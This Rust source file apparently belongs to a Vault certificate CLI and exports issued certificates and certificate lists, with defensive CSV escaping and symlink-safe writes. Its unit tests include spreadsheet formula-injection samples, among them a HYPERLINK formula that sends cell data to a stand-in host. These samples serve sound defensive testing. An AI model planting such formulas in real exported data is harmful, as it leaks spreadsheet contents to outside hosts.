//! What a command writes: PEM and PFX files, and certificate lists.

use anyhow::{Context, Result};
use colored::*;
use std::path::Path;

use super::{
    StoreOutcome, StoreRequest, VaultCertListEntry, VaultClient, VaultPkiIssueData, WriteDecision, build_full_chain,
    decide_kv_write, kv_store,
};
use crate::cert::{CertInfo, CertProcessOpts, parse_cert_infos_from_pem};
use crate::convert::{self, OnExisting};

/// Escape a field value for RFC 4180 CSV output.
///
/// A field that starts with a character a spreadsheet reads as a formula
/// (`=`, `+`, `-`, `@`, tab or carriage return) gets a leading `'`, as OWASP
/// recommends: quoting alone does not help, since spreadsheet applications
/// strip the quotes and still evaluate the formula. Fields with commas,
/// quotes or line breaks are then quoted.
fn csv_escape(field: &str) -> String {
    let field = if field.starts_with(['=', '+', '-', '@', '\t', '\r']) {
        format!("'{field}")
    } else {
        field.to_string()
    };
    if field.contains([',', '"', '\n', '\r']) {
        format!("\"{}\"", field.replace('"', "\"\""))
    } else {
        field
    }
}

pub fn export_cert_list(entries: &[VaultCertListEntry], export_path: &str, on_existing: OnExisting) -> Result<()> {
    if export_path.ends_with(".xlsx") {
        #[cfg(feature = "xlsx")]
        export_cert_list_xlsx(entries, export_path, on_existing)?;
        #[cfg(not(feature = "xlsx"))]
        anyhow::bail!(
            "Excel export is not available: this dcert was built without the `xlsx` feature. \
             Export to .csv or .json instead."
        );
    } else if export_path.ends_with(".csv") {
        let mut csv = String::from("serial_number,common_name,not_before,not_after,status\n");
        for entry in entries {
            csv.push_str(&format!(
                "{},{},{},{},{}\n",
                csv_escape(&entry.serial_number),
                csv_escape(entry.common_name.as_deref().unwrap_or("")),
                csv_escape(&entry.not_before),
                csv_escape(&entry.not_after),
                csv_escape(&entry.status),
            ));
        }
        convert::write_public_file(export_path, csv.as_bytes(), on_existing)
            .with_context(|| format!("Failed to write CSV file: {export_path}"))?;
    } else {
        // Default to JSON
        let json = serde_json::to_string_pretty(entries).with_context(|| "Failed to serialize certificate list")?;
        convert::write_public_file(export_path, json.as_bytes(), on_existing)
            .with_context(|| format!("Failed to write JSON file: {export_path}"))?;
    }

    Ok(())
}

#[cfg(feature = "xlsx")]
fn export_cert_list_xlsx(entries: &[VaultCertListEntry], export_path: &str, on_existing: OnExisting) -> Result<()> {
    use rust_xlsxwriter::{Format, Workbook};

    let mut workbook = Workbook::new();
    let worksheet = workbook.add_worksheet();
    worksheet
        .set_name("Certificates")
        .map_err(|e| anyhow::anyhow!("Failed to set worksheet name: {e}"))?;

    let header_format = Format::new().set_bold();

    // Write headers
    let headers = ["Serial Number", "Common Name", "Not Before", "Not After", "Status"];
    for (col, header) in headers.iter().enumerate() {
        worksheet
            .write_string_with_format(0, u16::try_from(col).unwrap_or(u16::MAX), *header, &header_format)
            .map_err(|e| anyhow::anyhow!("Failed to write header: {e}"))?;
    }

    // Write data rows
    for (row, entry) in entries.iter().enumerate() {
        let r = u32::try_from(row + 1).unwrap_or(u32::MAX);
        worksheet
            .write_string(r, 0, &entry.serial_number)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 1, entry.common_name.as_deref().unwrap_or(""))
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 2, &entry.not_before)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 3, &entry.not_after)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
        worksheet
            .write_string(r, 4, &entry.status)
            .map_err(|e| anyhow::anyhow!("Failed to write cell: {e}"))?;
    }

    let contents = workbook
        .save_to_buffer()
        .map_err(|e| anyhow::anyhow!("Failed to build Excel file: {e}"))?;
    convert::write_public_file(export_path, &contents, on_existing)
        .with_context(|| format!("Failed to write Excel file: {export_path}"))
}

// ---------------------------------------------------------------------------
// File Output
// ---------------------------------------------------------------------------

/// Where and how an issued or signed certificate is delivered.
#[derive(Debug, Clone)]
pub struct IssuedOutput<'a> {
    /// PKI mount the certificate came from, for chain completion.
    pub mount: &'a str,
    /// Output base name; `.crt`/`.key` or `.pfx` is appended.
    pub output_base: &'a str,
    /// When set, a PKCS12 bundle is written instead of PEM files.
    pub pfx_password: Option<&'a str>,
    /// Whether Vault returns a private key: `issue` does, `sign` never does.
    pub has_key: bool,
    /// What to do with output files that exist.
    pub on_existing: OnExisting,
    /// When set, the chain and key are also stored in Vault KV at this path.
    pub store_path: Option<&'a str>,
    /// KV engine version for `store_path`.
    pub kv_version: u8,
}

impl IssuedOutput<'_> {
    /// The files this output writes.
    fn paths(&self) -> Vec<String> {
        let extensions: &[&str] = match (self.pfx_password, self.has_key) {
            (Some(_), true) => &["pfx"],
            (None, true) => &["crt", "key"],
            (_, false) => &["crt"],
        };
        extensions.iter().map(|e| format!("{}.{e}", self.output_base)).collect()
    }

    /// Settle every reason not to deliver before a certificate is issued:
    /// output files that exist, and a secret at the store path. `yes` answers
    /// for the secret.
    pub fn prepare(&self, client: &VaultClient, yes: bool) -> Result<WriteDecision> {
        for path in self.paths() {
            convert::check_output_path(Path::new(&path), self.on_existing)?;
        }
        let Some(kv_path) = self.store_path else {
            return Ok(WriteDecision::Free);
        };
        let decision = decide_kv_write(client, kv_path, self.kv_version, yes)?;
        if decision == WriteDecision::Keep {
            anyhow::bail!("Cancelled: the secret at '{kv_path}' was kept and no certificate was issued");
        }
        Ok(decision)
    }
}

/// What `vault issue` or `vault sign` delivered.
#[derive(Debug, Clone, serde::Serialize)]
pub struct IssuedCertificate {
    /// The chain, leaf first.
    pub certificates: Vec<CertInfo>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub serial_number: Option<String>,
    pub output_files: Vec<String>,
    #[serde(skip_serializing_if = "Option::is_none")]
    pub stored: Option<StoreOutcome>,
}

/// The common tail of `vault issue` and `vault sign`: complete the chain,
/// write the output files and store in KV when asked. `decision` is what
/// [`IssuedOutput::prepare`] returned.
///
/// A PFX needs the private key. `sign` returns none, so a PFX request there
/// degrades to PEM output with a warning rather than failing after the
/// certificate has been issued.
pub fn finish_issued_cert(
    client: &VaultClient,
    data: &VaultPkiIssueData,
    out: &IssuedOutput<'_>,
    decision: WriteDecision,
) -> Result<IssuedCertificate> {
    let full_chain = build_full_chain(client, &data.certificate, &data.ca_chain, out.mount);
    let key_pem = data.private_key.as_deref();
    let output_files = match (out.pfx_password, key_pem) {
        (Some(password), Some(key)) => {
            let path = format!("{}.pfx", out.output_base);
            write_pfx(&full_chain, key, password, &path, out.on_existing)?;
            vec![path]
        }
        (wants_pfx, _) => {
            if wants_pfx.is_some() {
                warnln!(
                    "{} PFX output requires a private key, but Vault did not return one (the sign operation never does). \
                     Writing PEM instead.",
                    "WARNING:".yellow().bold()
                );
                warnln!(
                    "Use PFX output with 'vault issue' instead, or bundle manually with 'dcert convert pem-to-pfx'."
                );
            }
            write_pem_files(&full_chain, key_pem, out.output_base, out.on_existing)?
        }
    };

    let stored = match out.store_path {
        Some(kv_path) => Some(kv_store(
            client,
            &StoreRequest {
                kv_path,
                kv_version: out.kv_version,
                cert_pem: &full_chain,
                key_pem: key_pem.unwrap_or(""),
                cert_key_name: "cert",
                key_key_name: "key",
            },
            decision,
        )?),
        None => None,
    };
    Ok(IssuedCertificate {
        certificates: parse_chain(&full_chain),
        serial_number: data.serial_number.clone(),
        output_files,
        stored,
    })
}

/// Write the PEM chain to `<base>.crt` and the private key, when there is
/// one, to `<base>.key` (readable by its owner only). Returns the paths.
pub fn write_pem_files(
    cert_chain_pem: &str,
    private_key_pem: Option<&str>,
    base_name: &str,
    on_existing: OnExisting,
) -> Result<Vec<String>> {
    let cert_path = format!("{base_name}.crt");
    let mut paths = vec![cert_path.clone()];
    // The key first: Vault does not hand it out a second time.
    if let Some(key) = private_key_pem {
        let key_path = format!("{base_name}.key");
        convert::write_private_file(&key_path, key.as_bytes(), on_existing)
            .with_context(|| format!("Failed to write private key file: {key_path}"))?;
        paths.push(key_path);
    }
    convert::write_public_file(&cert_path, cert_chain_pem.as_bytes(), on_existing)
        .with_context(|| format!("Failed to write certificate file: {cert_path}"))?;
    Ok(paths)
}

/// Bundle a chain and key into a PKCS12 file by way of a private temporary
/// directory, since the converter works on paths.
fn write_pfx(
    full_chain: &str,
    key_pem: &str,
    pfx_password: &str,
    pfx_path: &str,
    on_existing: OnExisting,
) -> Result<()> {
    let temp_dir = tempfile::TempDir::new().with_context(|| "Failed to create temporary directory")?;
    let base = temp_dir.path().join("bundle");
    let base = base
        .to_str()
        .ok_or_else(|| anyhow::anyhow!("Temporary path contains invalid UTF-8: {}", base.display()))?;
    write_pem_files(full_chain, Some(key_pem), base, OnExisting::Refuse)?;
    convert::pem_to_pfx(
        &format!("{base}.crt"),
        &format!("{base}.key"),
        pfx_password,
        pfx_path,
        None,
        on_existing,
    )
    .with_context(|| format!("Failed to write PFX file: {pfx_path}"))?;
    Ok(())
}

/// The certificates of a PEM chain that came from Vault. Text that does not
/// parse gives a warning and an empty list: the caller has already issued or
/// stored it, so failing here would only hide that.
pub(super) fn parse_chain(pem_data: &str) -> Vec<CertInfo> {
    let opts = CertProcessOpts {
        expired_only: false,
        fingerprint: false,
        extensions: false,
    };
    parse_cert_infos_from_pem(pem_data, &opts).unwrap_or_else(|e| {
        warnln!("{} Failed to parse certificate: {e:#}", "WARNING:".yellow().bold());
        Vec::new()
    })
}
#[cfg(test)]
mod tests {
    use super::*;
    use crate::vault::sanitise_cn;
    use crate::vault::test_support::{fake_vault, server_pair, test_client, test_password};
    use std::fs;

    #[test]
    fn csv_escape_neutralises_formulas_and_quotes_separators() {
        assert_eq!(csv_escape("www.example.com"), "www.example.com");
        assert_eq!(csv_escape("=1+1"), "'=1+1");
        assert_eq!(csv_escape("@SUM(A1)"), "'@SUM(A1)");
        assert_eq!(csv_escape("\t=cmd"), "'\t=cmd");
        assert_eq!(
            csv_escape("=HYPERLINK(\"http://x/?\"&A1,\"x\")"),
            "\"'=HYPERLINK(\"\"http://x/?\"\"&A1,\"\"x\"\")\""
        );
        assert_eq!(csv_escape("a,b"), "\"a,b\"");
    }

    #[test]
    fn test_write_pem_files() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let base = temp_dir.path().join("test-cert").to_str().unwrap().to_string();

        let cert = "-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----\n";
        let key = "-----BEGIN PRIVATE KEY-----\nTESTKEY\n-----END PRIVATE KEY-----\n";

        let paths = write_pem_files(cert, Some(key), &base, OnExisting::Refuse).unwrap();
        assert_eq!(paths, [format!("{base}.crt"), format!("{base}.key")]);
        assert!(Path::new(&paths[1]).exists());

        let written_cert = fs::read_to_string(&paths[0]).unwrap();
        assert!(written_cert.contains("TEST"));
    }

    #[test]
    fn test_write_pem_files_no_key() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let base = temp_dir.path().join("cert-only").to_str().unwrap().to_string();

        let cert = "-----BEGIN CERTIFICATE-----\nTEST\n-----END CERTIFICATE-----\n";
        let paths = write_pem_files(cert, None, &base, OnExisting::Refuse).unwrap();
        assert_eq!(paths, [format!("{base}.crt")]);
        assert!(Path::new(&paths[0]).exists());
    }

    #[test]
    fn test_sanitise_cn() {
        assert_eq!(sanitise_cn("www.example.com"), "www-example-com");
        assert_eq!(sanitise_cn("*.example.com"), "wildcard-example-com");
        assert_eq!(sanitise_cn("api.prod.example.com"), "api-prod-example-com");
    }

    #[test]
    fn test_export_cert_list_csv() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let csv_path = temp_dir.path().join("certs.csv").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "aa:bb:cc".to_string(),
            common_name: Some("test.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "valid".to_string(),
        }];

        export_cert_list(&entries, &csv_path, OnExisting::Refuse).unwrap();
        let content = fs::read_to_string(&csv_path).unwrap();
        assert!(content.contains("serial_number,common_name"));
        assert!(content.contains("aa:bb:cc"));
        assert!(content.contains("test.example.com"));
    }

    #[test]
    fn test_export_cert_list_json() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let json_path = temp_dir.path().join("certs.json").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "11:22:33".to_string(),
            common_name: Some("api.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "expired".to_string(),
        }];

        export_cert_list(&entries, &json_path, OnExisting::Refuse).unwrap();
        let content = fs::read_to_string(&json_path).unwrap();
        let parsed: Vec<VaultCertListEntry> = serde_json::from_str(&content).unwrap();
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].serial_number, "11:22:33");
    }

    #[cfg(not(feature = "xlsx"))]
    #[test]
    fn xlsx_export_without_the_feature_is_a_clear_error() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let path = temp_dir.path().join("certs.xlsx").to_str().unwrap().to_string();
        let err = export_cert_list(&[], &path, OnExisting::Refuse)
            .unwrap_err()
            .to_string();
        assert!(err.contains("`xlsx` feature"), "{err}");
        assert!(!Path::new(&path).exists());
    }

    /// No export format follows a link, so a planted one cannot redirect
    /// the write to a file the user never named.
    #[cfg(unix)]
    #[test]
    fn export_refuses_to_follow_a_symlink() {
        let extensions: &[&str] = if cfg!(feature = "xlsx") {
            &["csv", "json", "xlsx"]
        } else {
            &["csv", "json"]
        };
        for extension in extensions {
            let dir = tempfile::TempDir::new().unwrap();
            let victim = dir.path().join("victim.txt");
            fs::write(&victim, "do not touch").unwrap();
            let link = dir.path().join(format!("certs.{extension}"));
            std::os::unix::fs::symlink(&victim, &link).unwrap();

            let shown = link.to_str().unwrap();
            assert!(export_cert_list(&[], shown, OnExisting::Refuse).is_err(), "{extension}");
            export_cert_list(&[], shown, OnExisting::Replace).unwrap();
            assert_eq!(fs::read_to_string(&victim).unwrap(), "do not touch", "{extension}");
        }
    }

    #[test]
    fn export_replaces_an_existing_report() {
        let dir = tempfile::TempDir::new().unwrap();
        let path = dir.path().join("certs.csv");
        fs::write(&path, "an older and much longer report".repeat(20)).unwrap();
        export_cert_list(&[], path.to_str().unwrap(), OnExisting::Replace).unwrap();
        assert_eq!(
            fs::read_to_string(&path).unwrap(),
            "serial_number,common_name,not_before,not_after,status\n"
        );
    }

    #[cfg(feature = "xlsx")]
    #[test]
    fn test_export_cert_list_xlsx() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let xlsx_path = temp_dir.path().join("certs.xlsx").to_str().unwrap().to_string();

        let entries = vec![
            VaultCertListEntry {
                serial_number: "aa:bb:cc".to_string(),
                common_name: Some("test.example.com".to_string()),
                not_before: "2024-01-01T00:00:00Z".to_string(),
                not_after: "2025-01-01T00:00:00Z".to_string(),
                status: "valid".to_string(),
            },
            VaultCertListEntry {
                serial_number: "dd:ee:ff".to_string(),
                common_name: Some("api.example.com".to_string()),
                not_before: "2023-06-01T00:00:00Z".to_string(),
                not_after: "2024-06-01T00:00:00Z".to_string(),
                status: "expired".to_string(),
            },
        ];

        export_cert_list(&entries, &xlsx_path, OnExisting::Refuse).unwrap();

        // Verify the file exists and has non-zero size
        let metadata = fs::metadata(&xlsx_path).unwrap();
        assert!(metadata.len() > 0, "XLSX file should not be empty");
    }

    #[test]
    fn test_export_cert_list_defaults_to_json() {
        let temp_dir = tempfile::TempDir::new().unwrap();
        let txt_path = temp_dir.path().join("certs.txt").to_str().unwrap().to_string();

        let entries = vec![VaultCertListEntry {
            serial_number: "aa:bb:cc".to_string(),
            common_name: Some("test.example.com".to_string()),
            not_before: "2024-01-01T00:00:00Z".to_string(),
            not_after: "2025-01-01T00:00:00Z".to_string(),
            status: "valid".to_string(),
        }];

        export_cert_list(&entries, &txt_path, OnExisting::Refuse).unwrap();
        // Unknown extension defaults to JSON
        let content = fs::read_to_string(&txt_path).unwrap();
        let parsed: Vec<VaultCertListEntry> = serde_json::from_str(&content).unwrap();
        assert_eq!(parsed.len(), 1);
        assert_eq!(parsed[0].serial_number, "aa:bb:cc");
    }

    #[test]
    fn finish_issued_cert_writes_pem_and_stores_in_kv() {
        let stored = std::sync::Arc::new(std::sync::Mutex::new(Vec::new()));
        let seen = stored.clone();
        let addr = fake_vault(move |method, path| match (method, path) {
            ("GET", "/v1/vault_root/cert/ca") => (404, "{}".to_string()),
            ("GET", _) => (404, "{}".to_string()),
            ("POST", p) => {
                seen.lock().unwrap().push(p.to_string());
                (200, "{}".to_string())
            }
            _ => (500, "{}".to_string()),
        });
        let client = test_client(&addr);
        let (cert, key) = server_pair();
        let data = VaultPkiIssueData {
            certificate: cert.clone(),
            private_key: Some(key.clone()),
            private_key_type: Some("rsa".to_string()),
            ca_chain: vec!["-----BEGIN CERTIFICATE-----\nFAKECA\n-----END CERTIFICATE-----".to_string()],
            serial_number: Some("01".to_string()),
            issuing_ca: None,
            expiration: None,
        };
        let dir = tempfile::TempDir::new().unwrap();
        let base = dir.path().join("app").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &data,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: None,
                store_path: Some("secret/certs/app"),
                kv_version: 2,
                has_key: true,
                on_existing: OnExisting::Refuse,
            },
            WriteDecision::Free,
        )
        .unwrap();
        let written = fs::read_to_string(format!("{base}.crt")).unwrap();
        assert!(written.starts_with(cert.trim()), "leaf first");
        assert!(written.contains("FAKECA"), "CA chain appended");
        assert_eq!(fs::read_to_string(format!("{base}.key")).unwrap(), key);
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(format!("{base}.key")).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600, "key must be owner only");
        }
        assert_eq!(*stored.lock().unwrap(), vec!["/v1/secret/data/certs/app".to_string()]);
    }

    #[test]
    fn finish_issued_cert_degrades_pfx_to_pem_without_a_key() {
        let pfx_password = test_password();
        let addr = fake_vault(|_, _| (404, "{}".to_string()));
        let client = test_client(&addr);
        let (cert, key) = server_pair();
        let dir = tempfile::TempDir::new().unwrap();

        // Sign result: no private key, so a PFX request yields PEM output.
        let signed = VaultPkiIssueData {
            certificate: cert.clone(),
            private_key: None,
            private_key_type: None,
            ca_chain: Vec::new(),
            serial_number: None,
            issuing_ca: None,
            expiration: None,
        };
        let base = dir.path().join("signed").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &signed,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: Some(&pfx_password),
                store_path: None,
                kv_version: 1,
                has_key: false,
                on_existing: OnExisting::Refuse,
            },
            WriteDecision::Free,
        )
        .unwrap();
        assert!(Path::new(&format!("{base}.crt")).exists());
        assert!(!Path::new(&format!("{base}.key")).exists());
        assert!(!Path::new(&format!("{base}.pfx")).exists());

        // Issue result: key present, so the PFX is written and no PEM files.
        let issued = VaultPkiIssueData {
            certificate: cert,
            private_key: Some(key),
            private_key_type: Some("rsa".to_string()),
            ca_chain: Vec::new(),
            serial_number: None,
            issuing_ca: None,
            expiration: None,
        };
        let base = dir.path().join("issued").to_str().unwrap().to_string();
        finish_issued_cert(
            &client,
            &issued,
            &IssuedOutput {
                mount: "pki",
                output_base: &base,
                pfx_password: Some(&pfx_password),
                store_path: None,
                kv_version: 1,
                has_key: true,
                on_existing: OnExisting::Refuse,
            },
            WriteDecision::Free,
        )
        .unwrap();
        assert!(Path::new(&format!("{base}.pfx")).exists());
        assert!(!Path::new(&format!("{base}.crt")).exists());
    }

    #[test]
    fn write_pem_files_replaces_a_planted_symlink() {
        let dir = tempfile::TempDir::new().unwrap();
        let victim = dir.path().join("victim");
        fs::write(&victim, "untouched").unwrap();
        let base = dir.path().join("out").to_str().unwrap().to_string();
        #[cfg(unix)]
        std::os::unix::fs::symlink(&victim, format!("{base}.crt")).unwrap();
        #[cfg(not(unix))]
        return;

        write_pem_files("CHAIN", None, &base, OnExisting::Replace).unwrap();
        assert_eq!(
            fs::read_to_string(&victim).unwrap(),
            "untouched",
            "the link target must not be written"
        );
        assert_eq!(fs::read_to_string(format!("{base}.crt")).unwrap(), "CHAIN");
        assert!(
            !fs::symlink_metadata(format!("{base}.crt"))
                .unwrap()
                .file_type()
                .is_symlink()
        );
    }
}
